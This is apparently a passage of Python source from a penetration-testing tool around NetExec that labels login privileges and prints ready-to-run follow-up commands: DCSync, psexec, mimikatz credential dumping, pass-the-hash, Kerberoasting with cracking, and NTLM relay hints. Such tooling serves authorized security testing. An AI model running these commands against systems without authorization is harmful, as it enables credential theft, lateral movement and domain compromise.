ADMIN_PWN3D = {"smb", "wmi", "mssql"}
# Purple means "you get a shell": that is what you act on, admin or not.
# Any winrm or rdp login is a shell; an ssh login is a shell unless nxc said
# otherwise ("Network Devices" = logged in, no usable shell).
SHELL_PROTOS = {
    "winrm": "SHELL · user, via Remote Management Users (or admin)",
    "rdp":   "SHELL · RDP login",
}


def _ssh_pwn3d_label(raw: str) -> str:
    """nxc ssh decides Pwn3d from `id; sudo -ln` on Linux (root, or sudo ALL
    without a password) and from `whoami /priv` on Windows: SeDebugPrivilege
    is an elevated admin shell, SeUndockPrivilege alone is an Administrators
    member whose shell is UAC-filtered, which nxc prints as 'with UAC'."""
    low = (raw or "").lower()
    if "with uac" in low:
        # nxc infers this from SeUndockPrivilege in `whoami /priv`. Standard
        # users on Windows 10 have that privilege too, so on its own it proves
        # nothing. The caller downgrades it when SMB or WMI on the same host
        # already said the account is not an admin.
        return "SHELL · admin? unconfirmed, nxc guessed from SeUndockPrivilege — run whoami /groups"
    if "windows" in low:
        return "ADMIN · elevated shell"
    return "ROOT · root shell, or sudo ALL without a password"


def privilege_label(is_guest: bool, is_admin: bool,
                    is_dc: bool, local_auth: bool,
                    protocol: str = "smb", raw: str = "") -> tuple[str, str]:
    """Qualifier shown next to a successful login, kept honest:
    Pwn3d on smb/wmi/mssql is administrative access, and on a DC with a domain
    cred that is Domain Admin; Pwn3d on winrm/rdp/ssh is an interactive shell,
    which is not the same as being an admin; a guest mapping is not real auth;
    else a plain valid user. Returns (ansi_color_prefix, bracket_text)."""
    proto = (protocol or "").lower()
    if is_guest:
        return (YELLOW, "[guest]")
    # A shell or an admin hit is purple: the thing to act on. Plain valid
    # users stay green, and green had come to mean nothing much.
    if proto == "ssh":
        if is_admin:
            lbl = _ssh_pwn3d_label(raw)
            return ((YELLOW if "unconfirmed" in lbl else RED + BOLD), f"[{lbl}]")
        if "network devices" in (raw or "").lower():
            return (GREEN, "[valid user · logged in, no usable shell]")
        return (MAGENTA + BOLD, "[SHELL · user]")
    if proto in SHELL_PROTOS:
        return (MAGENTA + BOLD, f"[{SHELL_PROTOS[proto]}]")
    if is_admin and is_dc and not local_auth and proto in ADMIN_PWN3D:
        return (RED + BOLD, "[DOMAIN ADMIN · admin on the DC]")
    if is_admin and proto == "mssql":
        return (RED + BOLD, "[SYSADMIN · on the SQL instance]")
    if is_admin:
        return (RED + BOLD, "[LOCAL ADMIN · Pwn3d on smb/wmi is the real admin test]")
    return (GREEN, "[valid local user]" if local_auth else "[valid user]")


# ─── Suggested commands ────────────────────────────────────────────────
def build_suggestions(s: Success, ip: str, hostname: str,
                      is_dc: bool, extra_hash: str|None) -> list[tuple[str,str]]:
    proto  = s.protocol
    user   = s.user or ""
    domain = s.domain or ""
    secret = s.secret or ""
    pth_hash = secret if s.is_hash else (extra_hash or "")

    qip = q(ip); quser = q(user); qdom = q(domain) if domain else "''"
    qpw = q(secret) if not s.is_hash else "''"
    if domain:
        url_pw   = f"{domain}/{user}:{secret}@{ip}"
        url_nopw = f"{domain}/{user}@{ip}"
    else:
        url_pw   = f"{user}:{secret}@{ip}"
        url_nopw = f"{user}@{ip}"
    qurl_pw   = q(url_pw);   qurl_nopw = q(url_nopw)
    qfqdn     = q(f"{hostname}.{domain}" if hostname and domain else (hostname or ip))
    qhash     = q(pth_hash) if pth_hash else "''"
    if domain and not s.is_hash:  qsmb_user = q(f"{domain}\\{user}%{secret}")
    elif not s.is_hash:           qsmb_user = q(f"{user}%{secret}")
    else:                         qsmb_user = q(f"{domain}\\{user}" if domain else user)

    e: list[tuple[str,str]] = []

    if s.auth_type == AuthType.PASSWORD:
        if proto == "smb":
            # shares/SAM/LSA are auto-pulled by cred-enum above, so suggest only
            # what is NOT already done — and gate admin-only actions on is_admin.
            if is_dc:
                if s.is_admin:   # admin on the DC == DCSync the whole domain
                    e.append(("secretsdump -just-dc (DCSync)",
                                  f"impacket-secretsdump -just-dc {qurl_pw}"))
                e.append(("smbclient (interactive)",
                              f"smbclient //{ip}/<SHARE> -U {qsmb_user}"))
            else:
                if s.is_admin:   # Pwn3d — get a SYSTEM shell / reuse creds elsewhere
                    e += [("psexec (SYSTEM shell)",
                               f"impacket-psexec {qurl_pw}"),
                          ("mimikatz (in-memory creds — run from SYSTEM shell)",
                               f"mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""),
                          ("secretsdump (re-dump / other hosts)",
                               f"impacket-secretsdump {qurl_pw}")]
                else:            # plain user — hunt readable shares for creds
                    e += [("enum4linux-ng",
                               f"enum4linux-ng -A -u {quser} -p {qpw} {qip}"),
                          ("spider shares for creds",
                               f"nxc smb {qip} -u {quser} -p {qpw} -M spider_plus")]
                e.append(("smbclient (interactive)",
                              f"smbclient //{ip}/<SHARE> -U {qsmb_user}"))
        elif proto == "winrm":
            e.append(("evil-winrm", f"evil-winrm -i {qip} -u {quser} -p {qpw}"))
        elif proto == "wmi":
            e.append(("wmiexec",    f"impacket-wmiexec {qurl_pw}"))
        elif proto == "rdp":
            e.append(("xfreerdp3",
                       f"xfreerdp3 /u:{quser} /p:{qpw} /d:{qdom} /v:{qip} "
                       f"/dynamic-resolution /drive:share,{HOME} /cert:ignore"))
        elif proto == "mssql":
            e.append(("mssqlclient",
                       f"impacket-mssqlclient {qurl_pw} -windows-auth"))
        elif proto == "ldap" and is_dc:
            e += [("kerbrute userenum",
                       f"kerbrute userenum --dc {qip} -d {qdom} "
                       f"/usr/share/seclists/Usernames/Names/names.txt"),
                  ("AS-REP roast + crack",
                       f"impacket-GetNPUsers {qdom}/{quser}:{qpw} -request "
                       f"-outputfile asrep.hash -dc-ip {qip}  &&  "
                       f"john --format=krb5asrep asrep.hash --wordlist={WORDLIST}"),
                  ("Kerberoast + crack",
                       f"impacket-GetUserSPNs -request -dc-ip {qip} "
                       f"{qdom}/{quser}:{qpw} -outputfile kerb.hash  &&  "
                       f"john --format=krb5tgs kerb.hash --wordlist={WORDLIST}"),
                  ("BloodHound",
                       f"bloodhound-python -u {quser} -p {qpw} -d {qdom} "
                       f"-dc {qfqdn} -ns {qip} -c All --zip"),
                  ("ldapdomaindump",
                       f"ldapdomaindump -u "
                       f"{q(domain+chr(92)+user) if domain else quser} "
                       f"-p {qpw} {qip}")]
        elif proto == "ldap":
            e.append(("ldapdomaindump",
                       f"ldapdomaindump -u "
                       f"{q(domain+chr(92)+user) if domain else quser} "
                       f"-p {qpw} {qip}"))
        elif proto == "ssh":
            e.append(("ssh",
                       f"ssh -o UserKnownHostsFile=/dev/null "
                       f"-o StrictHostKeyChecking=no {q(user+'@'+ip)}"))
            if s.is_admin and "with uac" in (s.raw_message or "").lower():
                e.append(("admin or not? nxc guessed from SeUndockPrivilege, which standard users have too",
                          "whoami /groups | findstr /i administrators   # listed = admin (UAC-filtered: bypass UAC); absent = plain user, go privesc"))
        elif proto == "ftp":
            e += [("ftp (active)",   f"ftp -A {qip}"),
                  ("wget recursive", f"wget -r ftp://{q(user)}:{q(secret)}@{ip}/")]
        elif proto == "vnc":
            e.append(("vncviewer", f"vncviewer {qip}"))
        elif proto == "nfs":
            e += [("showmount",   f"showmount -e {qip}"),
                  ("mount NFS",   f"sudo mkdir -p /mnt/nfs && "
                                  f"sudo mount -t nfs -o nolock,vers=3 "
                                  f"{ip}:<EXPORT> /mnt/nfs")]
    elif s.auth_type == AuthType.HASH:
        ha = q(pth_hash) if pth_hash else "NT"
        if proto == "smb":
            # shares auto-pulled by cred-enum; gate admin-only PtH actions.
            if is_dc:
                if s.is_admin:
                    e.append(("secretsdump -just-dc [PtH] (DCSync)",
                                  f"impacket-secretsdump -just-dc {qurl_nopw} -hashes :{ha}"))
                e.append(("smbclient [PtH]",
                              f"nxc smb {qip} -u {quser} -H {qhash} --shares  # then smbclient -N / --pw-nt-hash"))
            else:
                if s.is_admin:
                    e += [("psexec [PtH] (SYSTEM shell)",
                               f"impacket-psexec {qurl_nopw} -hashes :{ha}"),
                          ("mimikatz (in-memory creds — run from SYSTEM shell)",
                               f"mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\""),
                          ("wmiexec [PtH]",
                               f"impacket-wmiexec {qurl_nopw} -hashes :{ha}"),
                          ("secretsdump [PtH] (other hosts)",
                               f"impacket-secretsdump {qurl_nopw} -hashes :{ha}")]
                else:
                    e.append(("spider shares for creds [PtH]",
                                  f"nxc smb {qip} -u {quser} -H {qhash} -M spider_plus"))
        elif proto == "winrm":
            e.append(("evil-winrm [PtH]",
                       f"evil-winrm -i {qip} -u {quser} -H {qhash}"))
        elif proto == "wmi":
            e.append(("wmiexec [PtH]",
                       f"impacket-wmiexec {qurl_nopw} -hashes :{ha}"))
        elif proto == "rdp":
            e.append(("xfreerdp3 [PtH]",
                       f"xfreerdp3 /u:{quser} /pth:{qhash} /d:{qdom} /v:{qip} "
                       f"/dynamic-resolution /drive:share,{HOME} /cert:ignore"))
        elif proto == "mssql":
            e.append(("mssqlclient [PtH]",
                       f"impacket-mssqlclient {qurl_nopw} -hashes :{ha} -windows-auth"))
        elif proto == "ldap" and is_dc:
            e += [("BloodHound [PtH]",
                       f"bloodhound-python -u {quser} --hashes :{ha} "
                       f"-d {qdom} -dc {qfqdn} -ns {qip} -c All --zip"),
                  ("Kerberoast [PtH] + crack",
                       f"impacket-GetUserSPNs -request -dc-ip {qip} "
                       f"-hashes :{ha} {qdom}/{quser} -outputfile kerb.hash  &&  "
                       f"john --format=krb5tgs kerb.hash --wordlist={WORDLIST}")]
        elif proto == "ldap":
            e.append(("getTGT",
                       f"impacket-getTGT {qdom}/{quser} -hashes :{ha}"))
    elif s.auth_type == AuthType.KERBEROS:
        if proto == "smb":
            e.append(("psexec -k", f"impacket-psexec -k -no-pass {qurl_nopw}"))
            if is_dc:
                e.append(("secretsdump -k",
                           f"impacket-secretsdump -just-dc -k -no-pass {qurl_nopw}"))
        elif proto == "winrm":
            e.append(("evil-winrm -r",
                       f"evil-winrm -i {qip} -u {quser} -r {qdom}"))
        elif proto == "ldap" and is_dc:
            e.append(("BloodHound -k",
                       f"bloodhound-python -u {quser} -k --no-pass "
                       f"-d {qdom} -dc {qfqdn} -ns {qip} -c All --zip"))
    return e


# ─── Display ───────────────────────────────────────────────────────────
def build_suggestion_blocks(result: TargetResult, extra_hash: str|None
                            ) -> list[tuple[str, list[tuple[str,str]]]]:
    """[(PROTO header, [(label, cmd), ...]), ...] for every protocol a cred worked on."""
    if not result.successes:
        return []
    ip = result.real_ip or result.target

    def sort_key(s: Success) -> tuple[int,int]:
        try: return (ALL_PROTOCOLS.index(s.protocol), int(s.local_auth))
        except ValueError: return (len(ALL_PROTOCOLS), int(s.local_auth))

    # SMB and WMI settle the admin question for real; when they said "plain
    # user" the ssh "admin or not?" step has already been answered.
    not_admin = {s.user.lower() for s in result.successes
                 if s.protocol in ("smb", "wmi") and s.user and not s.is_admin}
    not_admin -= {s.user.lower() for s in result.successes
                  if s.protocol in ("smb", "wmi") and s.user and s.is_admin}
    seen: set[tuple[str,AuthType]] = set()
    blocks: list[tuple[str,list[tuple[str,str]]]] = []
    for s in sorted(result.successes, key=sort_key):
        k = (s.protocol, s.auth_type)
        if k in seen: continue
        seen.add(k)
        try:
            entries = build_suggestions(s, ip=ip, hostname=result.hostname,
                                        is_dc=result.is_dc, extra_hash=extra_hash)
            if s.user and s.user.lower() in not_admin:
                entries = [e for e in entries if not e[0].startswith("admin or not?")]
        except Exception as exc:
            entries = [("error", f"# builder failed: {exc}")]
        if entries:
            hdr = s.protocol.upper()
            if s.auth_type == AuthType.HASH:      hdr += "/PtH"
            elif s.auth_type == AuthType.KERBEROS: hdr += "/Kerberos"
            blocks.append((hdr, entries))
    return blocks


def print_suggested_commands(result: TargetResult, extra_hash: str|None) -> None:
    """Kept for callers; the host block prints the same thing under NEXT."""
    blocks = build_suggestion_blocks(result, extra_hash)
    if blocks:
        _section("NEXT: USE THE CREDS", f"{result.hostname or result.target}")
        _print_cmd_blocks(blocks)


# ─── Host block layout ─────────────────────────────────────────────────
# One ruled banner per section, so the eye finds PORTS / LOGINS / NEXT
# without reading. One blank line between sections, none inside.

def _section(title: str, sub: str = "") -> None:
    plain = f" {title} " + (f"·  {sub} " if sub else "")
    fill  = max(4, _SEP_W - len(plain) - 2)
    text  = f"{CYAN}{BOLD} {title} {RESET}" + (f"{DIM}·  {sub} {RESET}" if sub else "")
    print(f"\n{CYAN}──{RESET}{text}{CYAN}{'─' * fill}{RESET}", flush=True)


def _title(title: str, sub: str = "") -> None:
    """Matrix-mode heading: TITLE and its one-line subtitle, a thin rule under
    them. Calmer than _section's filled rule, which the host blocks use."""
    print(f"\n{BOLD}{title}{RESET}" + (f"   {DIM}{sub}{RESET}" if sub else ""))
    print(f"{DIM}{'─' * _SEP_W}{RESET}")


def _lead(n: int, text: str) -> None:
    """A numbered NEXT STEPS lead: the number in the section colour, the
    sentence bold, a blank line before it."""
    print(f"\n  {CYAN}{BOLD}{n}{RESET}  {BOLD}{text}{RESET}")


def _step(label: str, cmd: str | None = None) -> None:
    """One step under a lead, in the house scheme the host blocks use: an
    orange '# label' line, the command plain beneath it, copy-ready, and a
    blank line after so steps read apart. A label with no command is a
    note."""
    import textwrap
    width = max(60, _SEP_W - 7)
    for i, ln in enumerate(textwrap.wrap(label, width) or [label]):
        print(("\n     " if i == 0 else "     ") + f"{ORANGE}{'# ' if i == 0 else '  '}{ln}{RESET}")
    if cmd:
        for ln in cmd.split("\n"):
            print(f"       {ln}")


_FACT_RE = re.compile(r"\s*\((name|domain|signing|SMBv1|Null Auth|NTLM):\s*([^)]*)\)", re.I)

def _host_facts(info: str) -> tuple[str, str]:
    """'Windows 10 ... (name:MS01) (domain:x) (signing:True) (SMBv1:None)'
    -> ('Windows 10 ...', 'domain x · signing on · SMBv1 off')"""
    facts: list[str] = []
    for k, v in _FACT_RE.findall(info or ""):
        k, v = k.lower(), v.strip()
        if k == "name" or not v:
            continue                      # name is in the header; skip empty values
        if k == "domain":
            facts.append(f"domain {v}")
        elif k == "signing":
            facts.append("signing " + ("on" if v.lower() == "true" else "OFF" if v.lower() == "false" else v))
        elif k == "smbv1":
            facts.append("SMBv1 " + ("ON" if v.lower() == "true" else "off" if v.lower() in ("false", "none") else v))
        elif k == "null auth":
            facts.append("null session " + ("ALLOWED" if v.lower() == "true" else "no"))
        else:
            facts.append(f"{k} {v}")
    os_text = _FACT_RE.sub("", info or "").strip()
    if os_text.lower() in ("none", "unknown", "windows"):
        os_text = ""                      # nxc's placeholder when the OS is unreadable
    return os_text, " · ".join(facts)


def _collapse_ports(ports: list[tuple[int,str,str]]) -> list[tuple[str,str,str]]:
    """Fold a run of ephemeral ports (>= 49152) with the same service and
    version into one row: eight msrpc lines said one thing."""
    out: list[tuple[str,str,str]] = []
    i = 0
    while i < len(ports):
        p, svc, ver = ports[i]
        j = i
        while (j + 1 < len(ports) and ports[j+1][0] >= 49152 and p >= 49152
               and ports[j+1][1] == svc and ports[j+1][2] == ver):
            j += 1
        if j - i >= 2:
            out.append((f"{p}-{ports[j][0]}", svc, f"{ver}  ({j - i + 1} ports)".strip()))
        else:
            for k in range(i, j + 1):
                out.append((str(ports[k][0]), ports[k][1], ports[k][2]))
        i = j + 1
    return out


def _print_cmd_blocks(blocks: list[tuple[str, list[tuple[str,str]]]]) -> None:
    for hdr, entries in blocks:
        print(f"  {BOLD}{hdr}{RESET}", flush=True)
        for label, cmd in entries:
            print(f"    {ORANGE}# {label}{RESET}", flush=True)
            for ln in cmd.split("\n"):
                print(f"      {ln.strip()}", flush=True)


def _print_port_hints(hints: list[tuple[int|str, str]]) -> None:
    for port, hint in hints:
        label, cmds = _split_hint(hint)
        head = f"  {ORANGE}{str(port):<7}{RESET}"
        if label and (len(cmds) > 1 or len(cmds[0]) > 70):
            print(f"{head}{ORANGE}{label}{RESET}", flush=True)
            for c in cmds:
                print(f"         {c}", flush=True)
        else:
            print(f"{head}{(label + ': ') if label else ''}{'  '.join(cmds)}", flush=True)


def print_target_block(result: TargetResult, extra_hash: str|None,
                       verbose: bool) -> None:
    ip   = result.real_ip or result.target
    host = result.hostname or result.target

    has_hits   = bool(result.successes or result.guests or result.anon_smb)
    has_errors = any(m == "[!]" for lines in result.protocol_lines.values() for m, _ in lines)
    has_info   = any(m == "[*]" for lines in result.protocol_lines.values() for m, _ in lines)
    if (not has_hits and not has_errors and not has_info
            and not result.nmap_ports and not verbose):
        return

    # ── HOST ────────────────────────────────────────────────────────────
    print(f"\n\n{BOLD}{CYAN}{'━' * _SEP_W}{RESET}", flush=True)
    os_text, facts = _host_facts(result.target_info)
    if result.domain and "domain " in facts:
        facts = re.sub(r"domain \S+", f"domain {result.domain}", facts)
    is_dc = result.is_dc or any(p == 88 for p, _, _ in result.nmap_ports)
    dc = f"  {RED}{BOLD}[DC]{RESET}" if is_dc else ""
    line = f" {BOLD}{host}{RESET}  {ip}"
    if os_text: line += f"  {os_text}"
    if facts:   line += f"  {DIM}{facts}{RESET}"
    print(line + dc, flush=True)
    print(f"{BOLD}{CYAN}{'━' * _SEP_W}{RESET}", flush=True)

    # ── PORTS ───────────────────────────────────────────────────────────
    if result.nmap_ports:
        rows = _collapse_ports(result.nmap_ports)
        _section(f"PORTS ({len(result.nmap_ports)})", "tcp, from nmap")
        for port, svc, ver in rows:
            line = f"  {GREEN}{port:>11}{RESET}  {svc:<13}"
            if ver: line += f" {DIM}{ver}{RESET}"
            print(line.rstrip(), flush=True)

    # ── NOTABLE ─────────────────────────────────────────────────────────
    info  = result.target_info or ""
    notes: list[tuple[str, str]] = []
    if "SMBv1:True" in info:
        notes.append(("SMBv1 enabled (legacy)",
                      f"check MS17-010: nxc smb {ip} -M ms17-010  (verify before trusting)"))
    if "Null Auth:True" in info or (result.anon_smb and result.successes):
        notes.append(("null session allowed",
                      f"anyone can enumerate: nxc smb {ip} -u '' -p '' --shares --users --rid-brute"))
    if "signing:False" in info:
        notes.append(("SMB signing not required",
                      "relay candidate: ntlmrelayx with a coercion (PetitPotam/printerbug)"))
    errors = [(proto.upper(), msg) for key, lines in result.protocol_lines.items()
              for marker, msg in lines if marker == "[!]"
              for proto in [key.split("-", 1)[0]]]
    if notes or errors:
        _section("NOTABLE", "worth a look, not proven vulnerable")
        for what, how in notes:
            print(f"  {YELLOW}# {what}{RESET}", flush=True)
            print(f"    {how}", flush=True)
        for proto, msg in errors:
            print(f"  {YELLOW}[!]{RESET} {proto} {msg}", flush=True)

    # ── LOGINS ──────────────────────────────────────────────────────────
    def sort_key(s: Success) -> tuple[int,int]:
        try: return (ALL_PROTOCOLS.index(s.protocol), int(s.local_auth))
        except ValueError: return (len(ALL_PROTOCOLS), int(s.local_auth))

    hits = sorted(result.successes, key=sort_key)
    won_users = {s.user.lower() for s in result.successes if s.user}
    dead: dict[str, dict] = {}
    for key, lines in result.protocol_lines.items():
        proto = key.split("-", 1)[0]
        for marker, msg in lines:
            if marker != "[-]":
                continue
            user = msg.split(":", 1)[0].split("\\")[-1].strip()
            if not user:
                continue
            rec = dead.setdefault(user, {"protos": set(), "reasons": set()})
            rec["protos"].add(proto)
            rm = re.search(r"\b[A-Z]{2,}(?:_[A-Z0-9]+)+\b", msg)
            if rm:
                rec["reasons"].add(rm.group(0))
    dead = {u: r for u, r in dead.items() if u.lower() not in won_users}

    if hits or dead or result.guests:
        secrets = {s.secret for s in hits if s.secret}
        one = next(iter(secrets)) if len(secrets) == 1 else ""
        sub = (f"password {one}" if one and not any(s.is_hash for s in hits)
               else f"hash {one}" if one else "")
        _section("LOGINS", sub)
        # one row per protocol: who it was, where, what it gives you
        # What SMB and WMI said about each account. Those two protocols test
        # admin rights for real (admin shares, DCOM); ssh's "with UAC" is a guess.
        verdict_by_user: dict[str, bool] = {}
        for s in hits:
            if s.protocol in ("smb", "wmi") and s.user:
                verdict_by_user[s.user.lower()] = verdict_by_user.get(s.user.lower(), False) or s.is_admin
        rows = []
        for s in hits:
            scope = s.scope
            who = (f"{s.domain}\\{s.user}" if s.domain and scope == "domain" else s.user or "?")
            if scope == "local" and s.protocol in WINDOWS_PROTOS:
                who += " (local)"
            if not one and s.secret:
                who += f":{s.secret}"
            col, label = privilege_label(s.is_guest, s.is_admin, result.is_dc,
                                         scope == "local", s.protocol, s.raw_message)
            label = label.strip("[]")
            if (s.protocol == "ssh" and s.is_admin and "with uac" in (s.raw_message or "").lower()
                    and s.user and verdict_by_user.get(s.user.lower()) is False):
                col, label = MAGENTA + BOLD, "SHELL · user, not admin (SMB and WMI agree; ignore nxc's UAC guess)"
            auth = s.auth_type.value if s.auth_type != AuthType.PASSWORD else ""
            if auth: who += f"  ({auth})"
            rows.append((s.protocol.upper(), PROTOCOL_PORTS.get(s.protocol, 0), who, col, label, s.raw_message))
        w_who = min(max((len(r[2]) for r in rows), default=10), 44)
        any_flag = any("pwn3d" in (r[5] or "").lower() for r in rows)
        for proto, port, who, col, label, raw in rows:
            flag = ("Pwn3d!" if "pwn3d" in (raw or "").lower() else "") if any_flag else ""
            flagcol = f"{GREEN}{BOLD}{flag:<7}{RESET} " if any_flag else ""
            lead = (f"  {GREEN}[+]{RESET} {proto:<6}{(str(port) if port else ''):>5}  {who:<{w_who}}  {flagcol}")
            indent = 3 + 1 + 6 + 5 + 2 + w_who + 2 + (8 if any_flag else 0) + 1
            wrapped = _wrap(label, indent=indent)
            print(f"{lead}{col}{wrapped[0].lstrip()}{RESET}", flush=True)
            for ln in wrapped[1:]:
                print(f"{col}{ln}{RESET}", flush=True)
            if verbose:
                print(f"{' ' * indent}{DIM}{raw}{RESET}", flush=True)
        for user, rec in dead.items():
            protos = ", ".join(p for p in ALL_PROTOCOLS if p in rec["protos"])
            reason = " / ".join(sorted(rec["reasons"])) if rec["reasons"] else "rejected"
            print(f"  {RED}[-]{RESET} {user} — no auth on {protos} ({reason})", flush=True)
        for s in result.guests:
            print(f"  {YELLOW}[!]{RESET} guest mapping: {s.raw_message}"
                  f"{' (local)' if s.local_auth else ''}  {DIM}bad user, not real auth{RESET}", flush=True)

    # ── SHARES / LOOT ───────────────────────────────────────────────────
    if result.share_lines:
        _section("SHARES", "with the cred that worked")
        for line in result.share_lines:
            print(f"  {line}", flush=True)
    if result.cred_enum:
        for label, lines in result.cred_enum:
            loot = "SAM" in label or "LSA" in label or "GPP" in label or "hash" in label.lower()
            title = ("LOOT: " if loot else "") + label.upper()
            sub = ("crack or pass these" if loot else
                   "with the cred that worked" if "share" in label.lower() else f"{len(lines)} lines")
            _section(title, sub)
            for ln in lines[:60]:
                print(f"  {hl_hash(ln)}", flush=True)

    # ── BANNERS (verbose only: the host line already carries them) ─────
    if verbose:
        banners: dict[str, list[str]] = {}
        for proto in ALL_PROTOCOLS:
            for scope in (False, True):
                lines = result.protocol_lines.get(f"{proto}-{'local' if scope else 'domain'}")
                for marker, msg in (lines or []):
                    if marker == "[*]":
                        who = proto.upper() + ("/local" if scope else "")
                        banners.setdefault(msg, [])
                        if who not in banners[msg]: banners[msg].append(who)
                    elif marker == "[-]":
                        print(f"  {RED}[-]{RESET} {proto.upper()} {msg}", flush=True)
        if banners:
            _section("BANNERS", "what each protocol said")
            for msg, protos in banners.items():
                print(f"  {DIM}{', '.join(protos):<26}{RESET} {msg}", flush=True)

    # ── NEXT ────────────────────────────────────────────────────────────
    blocks = build_suggestion_blocks(result, extra_hash)
    if blocks:
        _section("NEXT: USE THE CREDS", "what the logins above let you run")
        _print_cmd_blocks(blocks)

    if result.nmap_ports:
        authed_ports = {PROTOCOL_PORTS[s.protocol] for s in result.successes if s.protocol in PROTOCOL_PORTS}
        if any(s.protocol == "smb" for s in result.successes):
            authed_ports |= {139, 445}
        hints = []
        for p, svc, _ in result.nmap_ports:
            if p in authed_ports:
                continue
            sl = (svc or "").lower()
            if p in PORT_HINTS:                       # known standard port
                hints.append((p, PORT_HINTS[p]))
            elif "http" in sl:                        # web on any port (incl. odd)
                hints.append((p, web_hint(p, tls=("ssl" in sl or "https" in sl))))
            else:                                     # odd port: match by -sV service
                sh = service_hint(svc)
                if sh:
                    hints.append((p, sh))
        if hints:
            win = next((s for s in result.successes if not s.is_guest), None)
            dom = result.domain or "<domain>"
            usr = (win.user if win else "") or "<user>"
            pw  = (win.secret if (win and not win.is_hash) else "") or "<pass>"
            fill = lambda p, h: (h.replace("{ip}", ip).replace("{port}", str(p))
                                  .replace("{domain}", dom).replace("{user}", usr)
                                  .replace("{pass}", pw))
            _section("NEXT: UNCRACKED PORTS", "recon on what no cred opened")
            _print_port_hints([(p, fill(p, h)) for p, h in hints])

    if result.anon_smb and not result.successes:
        _section("NEXT: NULL SESSION", "SMB answers without a password")
        _print_cmd_blocks([("SMB", [
            ("list shares",           f"smbclient -L //{ip} -N"),
            ("connect to a share",    f"smbclient //{ip}/<SHARE> -N"),
            ("enum4linux-ng",         f"enum4linux-ng -A {ip}"),
            ("nxc shares",            f"nxc smb {ip} -u '' -p '' --shares"),
            ("recursive pull SYSVOL", f"smbclient //{ip}/SYSVOL -N -c 'recurse ON; prompt OFF; mget *'"),
        ])])
    print(flush=True)


# ─── Input handling ────────────────────────────────────────────────────
def read_value_or_file(source: str) -> list[str]:
    if os.path.isfile(source):
        try:
            with open(source) as f:
                return [l.strip() for l in f if l.strip()]
        except OSError as exc:
            raise ValueError(f"Cannot read '{source}': {exc}") from exc
    return [source]

# A valid nxc -H value is the 32-char NT hash (or LM:NT). Anything else is
# a PHC-style string nxc will immediately reject: in secretsdump output the
# common sources of confusion are $DCC2$... (crack with hashcat -m 2100) and
# $krb5*$... (AS-REP/kerberoast tickets, -m 18200/13100). Spraying one wastes
# a round AND records a failed-login event on the target - so we drop them
# with a hashcat hint before they reach nxc.
_UNSPRAYABLE_PREFIXES = (
    ("$DCC2$",  "DCC2 (cached domain logon): crack with hashcat -m 2100"),
    ("$krb5asrep$", "AS-REP roast: crack with hashcat -m 18200"),
    ("$krb5tgs$",   "Kerberoast ticket: crack with hashcat -m 13100"),
    ("$krb5pa$",    "Kerberos pre-auth timestamp: crack with hashcat -m 7500"),
    ("$NT$",        "John-formatted NT hash: strip the $NT$ prefix and pass the 32-char hex"),
)
_NT_HASH_RE = re.compile(r"^[0-9a-fA-F]{32}(:[0-9a-fA-F]{32})?$")

def _filter_sprayable_hashes(hashes: list[str]) -> tuple[list[str], list[str]]:
    """Return (sprayable, rejections). A rejection is one explanatory line per
    hash that nxc cannot consume."""
    ok, rejected = [], []
    for h in hashes:
        hl = h.strip()
        if not hl:
            continue
        matched = False
        for pref, hint in _UNSPRAYABLE_PREFIXES:
            if hl.lower().startswith(pref.lower()):
                rejected.append(f"{hl[:60]}{'...' if len(hl) > 60 else ''}  →  {hint}")
                matched = True
                break
        if matched:
            continue
        if not _NT_HASH_RE.match(hl):
            rejected.append(f"{hl[:60]}{'...' if len(hl) > 60 else ''}  →  not an NT hash (expected 32 hex chars or LM:NT)")
            continue
        ok.append(hl)
    return ok, rejected

def _filter_sprayable_users(users: list[str]) -> tuple[list[str], int]:
    """Drop autologon placeholders (lines starting with '?' are the sentinel
    secretsdump writes when the policy records the hash but masks the user)."""
    ok = [u for u in users if not u.lstrip().startswith("?")]
    return ok, len(users) - len(ok)

def _expand_single(spec: str, max_hosts: int) -> list[str]:
    """Expand one target spec: CIDR, dash-range (1.2.3.4-6), or plain host."""
    if "/" in spec:
        try:
            net = ipaddress.ip_network(spec, strict=False)
        except ValueError:
            return [spec]
        if net.num_addresses > max_hosts:
            raise ValueError(f"{spec} expands to {net.num_addresses} hosts "
                             f"(cap: {max_hosts}). Use --max-cidr-hosts.")
        hosts = ([net.network_address] if net.num_addresses == 1
                 else list(net.hosts()))
        return [str(h) for h in hosts]
    m = re.match(r'^(\d{1,3}\.\d{1,3}\.\d{1,3}\.)(\d{1,3})-(\d{1,3})$', spec)
    if m:
        prefix, start, end = m.group(1), int(m.group(2)), int(m.group(3))
        if start > end or end > 255:
            raise ValueError(f"Invalid range: {spec}")
        count = end - start + 1
        if count > max_hosts:
            raise ValueError(f"{spec} expands to {count} hosts "
                             f"(cap: {max_hosts}). Use --max-cidr-hosts.")
        return [f"{prefix}{i}" for i in range(start, end + 1)]
    return [spec]


def expand_targets(specs: Iterable[str], max_hosts: int) -> list[str]:
    out: list[str] = []; seen: set[str] = set()
    for raw in specs:
        for chunk in raw.split(","):
            spec = chunk.strip()
            if not spec: continue
            for addr in _expand_single(spec, max_hosts):
                if addr not in seen: seen.add(addr); out.append(addr)
    return out

def parse_protocol_list(spec: str|None) -> list[str]:
    if not spec: return list(ALL_PROTOCOLS)
    items   = {s.strip().lower() for s in spec.split(",") if s.strip()}
    unknown = items - set(ALL_PROTOCOLS)
    if unknown:
        raise ValueError(f"Unknown protocol(s): {', '.join(sorted(unknown))}. "
                         f"Valid: {', '.join(ALL_PROTOCOLS)}")
    return [p for p in ALL_PROTOCOLS if p in items]


# ─── Port probe ────────────────────────────────────────────────────────
def tcp_probe(host: str, port: int,
              timeout: float = PORT_PROBE_TIMEOUT, retries: int = 1) -> bool:
    # retries>1 for lossy pivot tunnels: a single dropped SYN must not make a
    # live port look closed. Only a failure retries; a hit returns immediately.
    for attempt in range(max(1, retries)):
        try:
            with socket.create_connection((host, port), timeout=timeout):
                return True
        except (OSError, socket.timeout):
            if attempt + 1 < retries:
                continue
            return False
    return False

def probe_protocols(host: str, protos: list[str],
                    timeout: float = PORT_PROBE_TIMEOUT, retries: int = 1) -> list[str]:
    open_set: set[str] = set()
    with ThreadPoolExecutor(max_workers=10) as pool:
        futs = {pool.submit(tcp_probe, host, PROTOCOL_PORTS[p], timeout, retries): p
                for p in protos}
        for f in as_completed(futs):
            try:
                if f.result(): open_set.add(futs[f])
            except Exception: pass
